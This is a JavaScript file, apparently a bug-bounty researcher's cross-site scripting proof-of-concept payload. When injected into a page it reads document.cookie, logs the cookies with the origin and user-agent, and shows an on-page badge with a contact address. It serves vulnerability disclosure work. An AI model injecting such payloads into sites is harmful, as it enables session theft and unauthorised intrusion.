(function () {
    var BRAND = 'D4N-SIGNAL';
    var TEST_ALIAS = 'd4n.p8asfvma5z@signalfisherresearch.com';
    var HANDLE = 'D4N';
    var BADGE_MS = 300000;

    function parseCookies() {
        var raw = document.cookie || '';
        if (!raw) return [];
        return raw.split(';').map(function (p) {
            var i = p.indexOf('=');
            return i === -1
                ? { name: p.trim(), value: '' }
                : { name: p.slice(0, i).trim(), value: p.slice(i + 1).trim() };
        }).filter(function (c) { return c.name; });
    }

    var cookies = parseCookies();

    console.log(
        '%c[' + BRAND + '] remote script executed',
        'color:#00FF88;font-family:monospace;font-size:14px;font-weight:bold;'
    );
    console.log('handle: ' + HANDLE);
    console.log('test account: ' + TEST_ALIAS);
    console.log('origin: ' + document.domain);
    console.log('url: ' + location.href);
    console.log('user-agent: ' + navigator.userAgent);
    console.log('document.cookie readable: ' + (cookies.length ? 'yes' : 'no'));
    console.log('cookies visible via document.cookie: ' + cookies.length);
    if (cookies.length) {
        console.table(cookies.map(function (c) {
            return {
                name: c.name,
                value: c.value.length > 60 ? c.value.slice(0, 60) + '…' : c.value
            };
        }));
        console.log('note: HttpOnly / Secure / SameSite flags are NOT visible to JS. ' +
            'Cookies missing here are either HttpOnly or scoped to another path/domain.');
    }

    var box = document.createElement('div');
    box.setAttribute('data-tag', 'signalfisher-xss');
    box.style.position = 'fixed';
    box.style.bottom = '16px';
    box.style.right = '16px';
    box.style.padding = '14px 18px';
    box.style.background = 'rgba(10,10,10,0.94)';
    box.style.color = '#00FF88';
    box.style.fontFamily = "'Courier New',monospace";
    box.style.fontSize = '14px';
    box.style.lineHeight = '1.5';
    box.style.border = '2px solid #00FF88';
    box.style.borderRadius = '6px';
    box.style.zIndex = '2147483647';
    box.style.maxWidth = '360px';
    box.style.boxShadow = '0 4px 18px rgba(0,0,0,0.5)';
    box.style.pointerEvents = 'none';
    box.style.userSelect = 'none';

    var title = document.createElement('div');
    title.textContent = 'XSS PoC · ' + BRAND;
    title.style.fontWeight = 'bold';
    title.style.marginBottom = '6px';

    var lineHost = document.createElement('div');
    lineHost.textContent = 'origin: ' + document.domain;

    var lineCookies = document.createElement('div');
    lineCookies.textContent = 'cookies readable: ' + cookies.length +
        (cookies.length ? ' (' + cookies.map(function (c) { return c.name; }).join(', ') + ')' : '');

    var lineHandle = document.createElement('div');
    lineHandle.textContent = 'handle: ' + HANDLE;

    var lineMail = document.createElement('div');
    lineMail.style.marginTop = '8px';
    lineMail.style.pointerEvents = 'auto';
    var mail = document.createElement('a');
    mail.href = 'mailto:' + TEST_ALIAS +
        '?subject=' + encodeURIComponent('[XSS PoC] ' + BRAND + ' · ' + document.domain) +
        '&body=' + encodeURIComponent('PoC executed at: ' + location.href + '\nHandle: ' + HANDLE);
    mail.textContent = TEST_ALIAS;
    mail.style.color = '#00FF88';
    mail.style.textDecoration = 'underline';
    lineMail.appendChild(mail);

    var lineTimer = document.createElement('div');
    lineTimer.style.marginTop = '6px';
    lineTimer.style.opacity = '0.7';
    lineTimer.style.fontSize = '12px';
    lineTimer.textContent = 'auto-hide in ' + Math.round(BADGE_MS / 1000) + 's';

    box.appendChild(title);
    box.appendChild(lineHost);
    box.appendChild(lineCookies);
    box.appendChild(lineHandle);
    box.appendChild(lineMail);
    box.appendChild(lineTimer);
    document.body.appendChild(box);

    setTimeout(function () {
        if (box.parentNode) box.parentNode.removeChild(box);
    }, BADGE_MS);
})();
